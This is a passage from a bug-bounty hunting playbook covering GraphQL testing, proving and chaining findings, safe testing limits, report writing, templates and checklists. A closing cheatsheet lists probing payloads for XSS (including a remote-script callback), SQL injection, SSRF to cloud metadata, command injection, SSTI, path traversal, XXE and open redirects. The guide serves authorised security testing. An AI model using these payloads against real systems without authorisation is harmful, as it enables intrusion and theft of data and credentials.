- [ ] Wrap it: `{"profile":{"role":"admin"}}` sometimes skips the serializer
- [ ] Try registration, invite and import paths. Importers are the least defended write path

**Hit looks like** Only a finding when the field does something: `nickname` is nothing, `role` is critical. Check the effect, not the response, because the server may echo your input and ignore it.

**Proof to save** The update request, the follow-up `GET` showing it persisted, the request proving the privilege works.

**Severity** Critical for role or tenant change, high for bypassing payment or verification.

### 24. GraphQL

**WSTG v4.2:** WSTG-APIT-01 (Testing GraphQL).

Using GraphQL's flexibility against it.

- [ ] Introspect
- [ ] If introspection is off, use field suggestions. A typo returns "did you mean" hints. Tools: `clairvoyance`, `graphql-cop`
- [ ] Query another user's object by id with the fields you need. Resolvers often forget the per-field check
- [ ] Try the admin mutations in the schema as a lower role
- [ ] Test aliases to beat a rate limit that counts HTTP requests
- [ ] Read the errors. They leak field names, resolver paths and sometimes SQL

```graphql
{__schema{types{name fields{name type{name kind ofType{name}}}}}}
```

```graphql
{user(id:"<victim-id>"){email phone privateNotes}}
```

```graphql
{mutation{a:login(user:"x",pass:"1"){token} b:login(user:"x",pass:"2"){token}}}
```

**Hit looks like** Introspection alone is low; schema access plus a missing field check is the finding. BOLA in GraphQL is the same bug as in REST.

**Proof to save** The schema fragment, the query that returned another user's data, the response, the aliased request.

**Severity** High for another user's data, critical if a mutation gives admin. Do not prove DoS with a huge query.

## Judge the finding

Where a finding becomes a report, or dies before wasting anyone's time.

### Proving impact

Answer the only question triage asks: what can an attacker actually do?

1. **Walk the ladder and stop at the first true rung:** see something that is not yours, change something that is not yours, act as another user, act as an admin, execute code on their server, reach their internal network.
2. **Use your own two accounts.** A reaching B, both created by you, is the cleanest proof there is.
3. **Take one record, not a dump.** One row, one file, screenshot with values blurred.
4. **Show the difference, not the volume.** "This returns another user's data when I change the id" is complete.
5. **Write the attacker sentence:** "An attacker with any account can read any other user's invoices by changing one number, without special access." If it is true, the report is ready.
6. **Quantify only what the program states.** Otherwise say "any user".

**Hit looks like** A bug needing an unlikely precondition is still valid, but say the precondition in the first line. A bug that only affects your own account, or needs an attacker who is already admin, is not impact.

**Proof to save** The one request and one response that show the impact, plus the attacker sentence.

### Chaining bugs

Two low findings turned into one real attack, without inventing steps.

1. **Write what each bug gives you.** Open redirect gives a trusted URL. Self-XSS gives script in your own session. SSRF gives a request from their network.
2. **Find the bridge:** what turns A's output into B's input. A URL, a token, a file, a request, a user action.
3. **Test the chain end to end with your own accounts**, including the victim click.
4. **Check every link is real.** One assumed step makes the whole chain a fantasy.
5. **Use the known pairs:** open redirect plus OAuth `redirect_uri` is token theft; host header plus reset is takeover; self-XSS plus CSRF is stored XSS; SSRF plus metadata is credentials; IDOR plus an email field is a phishing list; cache poisoning plus reflected XSS is XSS for everyone; CORS plus subdomain takeover is authenticated reads.

**Hit looks like** Report the chain as one finding with the steps in order, not three reports hoping the triager connects them. "Requires one click" is fine; "requires the victim to paste code" is self-XSS with extra steps.

**Proof to save** The chain step by step, each step's request or screenshot, in one document. A short video is the strongest form.

### Safe testing limits

Knowing where to stop before stopping becomes a decision. The line never moves: proof, not damage.

1. **Stop at one record** of someone else's data.
2. **Stop at the first command output.** `id` is enough: no shell, no writes, no persistence.
3. **Stop at the callback.** One DNS or HTTP hit proves SSRF, blind XSS or command injection.
4. **Stop at the login.** Default creds that work: log in, screenshot, log out.
5. **Stop at the first successful write.** One harmless object, deleted if you can.
6. **Stop when you feel the "one more thing" pull.** That is when people cause incidents.

**Hit looks like** Never delete or modify other people's data, email real users, use a found credential past one read, push a DoS past the first sign, or touch a connected system that is not in scope. If you go too far, say it fast: what you did, when, what it affected, what you did to undo it.

**Proof to save** Everything gets proven with accounts you created. That one rule prevents almost every incident a hunter can cause.

### False positives

Killing bad findings before they cost you a report. Every N/A costs credibility.

1. **Reproduce from a clean session:** new browser, new login, no cached state.
2. **Try a second account.** Works for yours only means a bug in your data.
3. **Check the data is private.** A name and avatar from a public profile is not a leak.
4. **Check you did not cause it.** Your own earlier request may have created that state.
5. **Read the body, not the status.** A 200 with `{"error":"forbidden"}` is a 403 in a costume.
6. **Check the endpoint is still used.** A dead 2019 endpoint may be worthless or the find of the month.
7. **Check the browser and the WAF.** An extension can fake an XSS; a Cloudflare 403 is not an access control bug.
8. **Re-read the exclusions**, then ask: would a real attacker with no special access do this in one step?

**Hit looks like** The classic set: HTML-encoded reflection, a 403 that becomes 200 on an empty page, `ACAO: *` on a public endpoint, a missing `HttpOnly` with no XSS, a version header, clickjacking with nothing to click, a 20ms timing difference.

**Proof to save** Can you write one sentence a busy security engineer would accept? If you need "in theory" or "could potentially", it is not ready.

### Not a bug

The list that looks like findings and is not.

1. **Skip missing headers:** no `X-Frame-Options` on a page with nothing to click, no HSTS, no `Referrer-Policy`, no `X-Content-Type-Options`.
2. **Skip cookie flags alone**, version disclosure, empty directory listings, autocomplete on password fields, CSRF on logout, rate limiting with no impact.
3. **Skip self-XSS, open redirect alone, clickjacking with no sensitive action, CORS `*` without credentials, missing SPF/DKIM/DMARC** with no demonstrated spoof.
4. **Skip theoretical DoS.** No program wants one proved.
5. **Treat as low at best:** account enumeration alone, verbose errors with nothing sensitive, exposed API docs, a plugin version with no exploit path.

**Hit looks like** The gap between bad practice and vulnerability is impact. If a real attacker gains nothing, it is not a bug however untidy it looks.

**Proof to save** Keep a personal list of what each program rejected and why. After twenty N/As the pattern is clear, and the pattern is what makes the next hundred reports pay.

## Reporting

Write a nice report. Make it as easy as possible for the person reading it.

The bug is half the work. The report decides whether you get paid.

### Report anatomy

A report a busy triager can read in two minutes and reproduce in five.

1. **Title:** one line, what and where. `IDOR in /api/v2/invoices lets any user read another org's invoices`.
2. **Summary:** three sentences. What the app does wrong, what an attacker does, what it means.
3. **Steps to reproduce:** numbered and exact, every request and value in order, starting from "log in as user A".
4. **Impact:** the attacker sentence plus what a real attacker does with it.
5. **Evidence:** raw requests and responses, screenshots, video, redacted.
6. **Affected asset:** exact host and endpoint, matching the scope list.
7. **Remediation:** one or two lines. Optional, and it shows you understood the bug.
8. **Notes:** preconditions and what you did not test.

**Hit looks like** Short sentences, no drama: "any authenticated user can read any invoice" beats "a critical authorization bypass vulnerability was discovered". No "could potentially", exact values not descriptions, one bug per report, requests in code blocks.

**Proof to save** Read it as the triager with 40 more in the queue. Can you reproduce it without asking a question? If not, fix it.

### Titles and summaries

The two things a triager reads first, and often the only two before a severity is set.

1. **Pattern:** `<bug class> in <exact location> allows <actor> to <impact>`. Under about 100 characters, no "urgent", no exclamation marks.
2. **Good:** `Password reset token is not bound to the user, allowing account takeover of any account`.
3. **Bad:** `Critical vulnerability found`, `IDOR`, `Authorization bypass in the API`, `XSS on example.com`.
4. **Summary, sentence one:** what the app does wrong. "The invoice endpoint authorizes the session but not the invoice's owner."
5. **Sentence two:** what an attacker does. "Any logged-in user can change the invoice id and receive another organization's invoice, including billing address and line items."
6. **Sentence three:** what it means. "This exposes billing data for every customer, with no special access required."

**Hit looks like** Impact in the title sets the severity conversation; impact in paragraph four gets rated P3 before anyone reads it. Do not inflate a name read into "full account takeover", and do not undersell a tenant read as "some data".

**Proof to save** Read the top disclosed reports on HackerOne. They read like bug reports, not blog posts.

### Evidence and PoCs

Everything a triager needs to reproduce it without asking, and without exposing anyone's data.

1. **Paste raw requests** with headers, cookies (redacted) and body, and raw responses trimmed to the proving part.
2. **Number the sequence** when state matters: request 1 creates, request 2 reads as the other user.
3. **Screenshot anything visual**, cropped to what matters.
4. **Record 30 to 60 seconds of video** for chains, races and timing.
5. **Ship a standalone HTML file** for CORS, CSRF, postMessage and clickjacking.
6. **Redact real names, emails, phones, addresses and cards**, keeping the structure (`user@example.com`). Redact your own tokens too.

**Hit looks like** Weak PoCs: a screenshot with no request behind it, a 40MB zip marked "see attached", steps that skip how you got the victim's id, a video with no URL bar. If it cannot be reproduced in two minutes, it bounces back and you lose a week.

**Proof to save** Evidence should be boring and complete. The exciting part is the impact sentence, and that is one line.

### Impact and severity

Rating the bug the way the program will, and making the case in one sentence.

1. **Count the four things that move severity:** what the attacker needs, what they get, whose data, how hard it is.
2. **Use the honest bands.** Critical: RCE, admin takeover, cross-tenant data at scale, cloud credentials. High: another user's sensitive data, single-user takeover, auth bypass, SQLi with data. Medium: limited exposure, stored XSS without session access, CSRF on a sensitive action, SSRF with internal reach but no read. Low: enumeration, mild logic bugs, clickjacking with a mild action. Informational: best practice.
3. **Write the case in their words:** "Any authenticated user can read any other organization's invoices. With roughly 40,000 organizations on the platform (per your pricing page), this exposes billing data for all of them."
4. **Add what an attacker does with it:** sell the data, target the biggest customers, social-engineer support.

**Hit looks like** Do not argue severity in the first message: state impact and let them rate it. CVSS is a tool, not an argument, and business context beats the score: a medium on payments can pay more than a high on a blog comment.

**Proof to save** If you disagree, be specific: "your rating assumes the victim's session, but the PoC works without it" is an argument. "This is clearly critical" is not.

### The triage conversation

Getting a fair outcome from a human with forty other reports.

1. **Answer fast and precisely.** They ask for the request, you send the exact request.
2. **Do not argue duplicates.** Ask which report it duplicates, learn what the original had, move on.
3. **Read the N/A reason**, then check whether they missed a step. If they did, reply once with that step.
4. **Ask one question, not five.** "Is the missing authorization on the write path in scope? The read is closed as intended, but the write lets a user change another org's settings."
5. **Escalate only with new evidence.**
6. **Accept the answer.** "Working as intended" is them telling you their model.
7. **Ask for the retest** when they say fixed.

**Hit looks like** Short, factual, no emotion, no implying incompetence, never a threat about disclosure. Triagers remember names, and a reasonable hunter gets the benefit of the doubt on a borderline severity.

**Proof to save** Keep every exchange in the target note: the reason, the severity, the payout, the date.

### After the report

Closing the loop. A finding that is reported and forgotten is half-used.

1. **Track it:** status, date, triager, severity, payout.
2. **Retest when it is marked fixed.** Same request, same accounts. A partial fix is a new finding.
3. **Look for the sibling bugs.** A missing check on `/invoices` usually means the same check is missing on `/estimates`.
4. **Ask about disclosure** once the fix ships, and write it up only if they allow naming the target.
5. **Save the lesson:** three lines in `lessons.md`, and update one section of this file.
6. **Follow the money.** If a bounty is agreed and unpaid after the stated window, ask once, politely.

**Hit looks like** Wait for permission before publishing, no exceptions. Strip the target if they did not allow naming: the technique is the value. Include the failed attempts, because that is where people learn.

**Proof to save** The retest is the cheapest way to learn how developers think. Sometimes they fix the symptom and leave the cause, and that is the next report.

## Templates

The paperwork. Copy, fill, send.

### Report template

Copy everything below the line.

---

````markdown
## Title

`<Bug class> in <endpoint or feature> allows <actor> to <impact>`

Example: `IDOR in GET /api/v2/invoices/{id} allows any authenticated user to read another organization's invoices`

## Summary

<One sentence: what the app does wrong.>

<One sentence: what an attacker does, with which access.>

<One sentence: what they gain, and who it affects.>

## Steps to reproduce

1. Log in as user A (`attacker@example.com`) on `https://app.example.com`.
2. Create an invoice in organization A. Note its id: `1042`.
3. Log in as user B (`victim@example.com`) in organization B. Create an invoice, note its id: `2087`.
4. As user A, send:

```
GET /api/v2/invoices/2087 HTTP/1.1
Host: app.example.com
Cookie: session=<user A session>
```

5. The response is HTTP 200 and contains organization B's invoice:

```
{"id":2087,"org":"B","amount":4500,"billing_email":"victim@example.com", ...}
```

## Impact

<The attacker sentence.>

Example: Any authenticated user can read any other organization's invoices by changing one number. Invoices include billing address, line items and contact email, so this exposes customer billing data for every organization on the platform, with no special access required.

## Affected asset

`https://app.example.com/api/v2/invoices/{id}` (in scope per the program's asset list)

## Evidence

- Request and response above, captured on <date>.
- Screenshot: `idor-invoice.png` (values redacted).
- Video: `idor-invoice.mp4` (optional, 40s).

## Remediation

Authorize the invoice against the session's organization on read, not only on write, and apply the same check to the list and export endpoints.

## Notes

- Tested with two accounts I created. No other user's data was accessed beyond the one record shown.
- The same endpoint on `/api/v1` behaves the same way.
````

---

### Target note template

One file per program, kept out of the repo, in your notes folder.

```markdown
# <Program name>

Program URL:
Platform:
Date started:
Status: active | parked | dead

## Scope (copied exactly, dated <date>)
- in:
- out:
- bug types excluded:
- rules:

## Accounts
- A: attacker-a@example.com (role: user)
- B: victim-b@example.com (role: user, org B)
- C: admin-c@example.com (role: admin, my own org)
(passwords in the password manager, never here)

## Hosts
| host | ip | status | tech | tag | note |
|---|---|---|---|---|---|

## Features worth testing
1. billing / invoices
2. team invites
3. export

## Interesting endpoints
| method | path | auth | note |
|---|---|---|---|

## Leads (work top down)
- [ ] invoice id swap on /api/v2/invoices
- [ ] invite accept while logged into another org
- [ ] export job: does it filter by org?

## Dead ends (with the request)
- SQLi on `q`: quote escaped, no error, no delay. Tested <date>.
- `/admin` 403 for user A, 403 with X-Original-URL too.

## Findings
| date | title | status | severity | payout | report id |
|---|---|---|---|---|---|

## Session log
- <date>: recon pass done, 42 hosts, 9 apps. Next: invoice id swap.
```

**Hit looks like** No passwords, no tokens, no real user data in this file. Every dead end carries the request that proved it dead, and the session log is updated before you close the laptop.

### Recon sheet

The inventory. One row per thing worth testing, in a spreadsheet or a markdown table.

| Column | Fill it with | Example |
|---|---|---|
| Asset | host, app or API | `app.example.com` |
| Type | web, api, mobile, cloud, infra | `api` |
| Tech | framework, server, auth | `Rails, JWT, Google SSO` |
| Auth needed | none, user, admin, unknown | `user` |
| Feature | the interesting thing it does | `invoices, export, invites` |
| Why interesting | one sentence, my words | `org-scoped objects with sequential ids` |
| Priority | 1 to 3 | `1` |
| Status | not looked, looking, dead end, finding | `looking` |
| Last touched | date | `2026-12-22` |
| Note | one line on what happened | `id swap blocked on read, not on export` |

**Hit looks like** Ten priority-1 rows means nothing is priority 1, so cap it at five. Keep the status current and delete rows that are pure noise. The target note holds the detail, the sheet holds the ranking.

### Lessons file

`lessons.md`, one per hunter, kept out of the repo. Three lines per lesson, written the same day.

```markdown
# Lessons

## <bug class>
- **Tell:** what made me look there.
- **Check:** the test to add to the section that missed it.
- **Reported:** date, program type, outcome.
```

**Hit looks like** A lesson that changes a checklist line or a habit. Anything else is a note, and notes belong in the target note, not here.

## Checklists

The short version of everything. Open these during a hunt, not the long sections.

### Per-endpoint checklist

Two minutes per interesting request, before you move on.

**The basics**

- [ ] Does it need auth? Try without the cookie
- [ ] Does it need a role? Try the low-privilege account
- [ ] Does it check ownership? Swap the id with B's object
- [ ] Does it check the parent? Change the org, tenant or team id
- [ ] Does the method matter? Try `PUT`, `PATCH`, `DELETE`, `OPTIONS`

**The inputs**

- [ ] Every parameter reflected? Check the context, then XSS
- [ ] Every parameter in a query? A quote, then a boolean pair
- [ ] Any URL or host parameter? SSRF with a callback
- [ ] Any file path or name? Traversal
- [ ] Any template rendered to a document? SSTI probe
- [ ] JSON body? Add `role`, `is_admin`, `tenant_id`, `verified`

**The response**

- [ ] Status differences with different inputs
- [ ] Errors that leak paths, versions or queries
- [ ] Content length differences with the same status
- [ ] Changing headers: `Location`, `Set-Cookie`, `Access-Control-Allow-Origin`
- [ ] Timing differences (three runs minimum)

**The context**

- [ ] In JS but not in the UI?
- [ ] An older API version?
- [ ] Does the mobile app call it differently?
- [ ] Is it cacheable? What is in the cache key?

**Before moving on**

- [ ] One line in the note: what you tried, what happened
- [ ] Raw request saved if something changed
- [ ] Added to open leads with the next step

### Quick wins

Thirty minutes of cheap checks for when a session is going nowhere.

1. **`/admin`, `/api`, `/graphql`, `/actuator`, `/swagger.json`, `/.git/config`, `/.env`** on the main app. Five minutes.
2. **Password reset flow.** Request one for your own account, read the link, try a host header, try the token twice, try it with a different email. Ten minutes.
3. **Registration with an extra field:** `{"email":"x","password":"y","role":"admin","is_admin":true}`, then check your own profile.
4. **Two-account id swap** on the most valuable object: invoice, order, file, message.
5. **`OPTIONS` and `TRACE`** on the main API path.
6. **Old API version:** `/api/v1` where the app uses `/v2`.
7. **CORS:** `Origin: https://evil.com` on an authenticated endpoint.
8. **Error harvest:** a bad type, bad JSON, a huge number, then read the responses.
9. **Takeover scan** on the host list you already have: `nuclei -l hosts.txt -tags takeover`.
10. **JS grep** for `api`, `internal`, `admin`, `token`, `key` in bundles you already downloaded.

**Hit looks like** A hit means stop the checklist and follow it until it is proven or dead. Nothing hitting is normal and it is information: the easy layer is gone, so go back to the inventory or write the session up.

### Payload cheatsheet

The syntax you always forget. Context first, payload second.

**XSS**

```
HTML body        <img src=x onerror=alert(1)>
HTML body        <svg onload=alert(1)>
attribute        " onmouseover="alert(1)
attribute        '><script>alert(1)</script>
inside script    </script><script>alert(1)</script>
inside script    '-alert(1)-'
href/src         javascript:alert(1)
no parens        <img src=x onerror=alert`1`>
blind            <script src=//my.collab/x.js></script>
```

**SQL injection**

```
error            '
boolean          ' AND 1=1-- -     /  ' AND 1=2-- -
time (mysql)     ' AND SLEEP(5)-- -
time (postgres)  ';SELECT pg_sleep(5)-- -
time (mssql)     ';WAITFOR DELAY '0:0:5'-- -
union            ' UNION SELECT 1,version(),3-- -
order by         ' ORDER BY 1-- -
```

**SSRF**

```
local            http://127.0.0.1:80/
local bypass     http://127.1/  http://0.0.0.0/  http://2130706433/
ipv6             http://[::1]/  http://[::ffff:127.0.0.1]/
dns              http://127.0.0.1.nip.io/
userinfo         http://target.com@127.0.0.1/
aws metadata     http://169.254.169.254/latest/meta-data/iam/security-credentials/
gcp metadata     http://metadata.google.internal/computeMetadata/v1/  (+ Metadata-Flavor: Google)
azure metadata   http://169.254.169.254/metadata/instance?api-version=2021-02-01  (+ Metadata: true)
```

**Command injection**

```
; id
| id
&& id
$(id)
`id`
%0a id
; sleep 5
| nslookup my.collab
```

**SSTI**

```
{{7*7}}          Jinja2, Twig
{{7*'7'}}        7777777 = Twig, 49 = Jinja2
${7*7}           Freemarker, JSP EL
<%= 7*7 %>       ERB, EJS
#{7*7}           Ruby
{7*7}            Smarty
{{config}}       Jinja2, if it renders you have object access
```

**Path traversal**

```
../../../../etc/passwd
..%2f..%2f..%2fetc%2fpasswd
....//....//....//etc/passwd
..%252f..%252f..%252fetc%252fpasswd
/etc/passwd
C:\Windows\win.ini
```

**Open redirect**

```
//evil.com
https://target.com@evil.com
https://target.com.evil.com
\/\/evil.com
%2f%2fevil.com
/redirect?url=//evil.com
```

**XXE**

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```

**Hit looks like** These are shapes, not a script. Change them per target and check the context before firing, because a payload that does not fit the parser is noise in the logs.

### Tool commands

The flags you forget most. The rest of the commands sit in the recon section where you use them.

```bash
subfinder -d example.com -all -silent            # passive subs
cat subs.txt | alterx -silent | dnsx -a -resp    # permutations
httpx -l resolved.txt -title -tech-detect -sc    # probe
ffuf -u https://x/FUZZ -w list.txt -fs 1234 -t 40  # content, catch-all filtered
katana -u https://x -jc -d 4 -silent             # crawl + JS
gau example.com | sort -u                        # archive URLs
naabu -host x -top-ports 1000 -silent            # ports
interactsh-client -v                             # callbacks
```

**Hit looks like** Keep concurrency low and halve every default on a live target. Log everything to a dated file so the report can quote the command, and read a template before running it because some send writes.
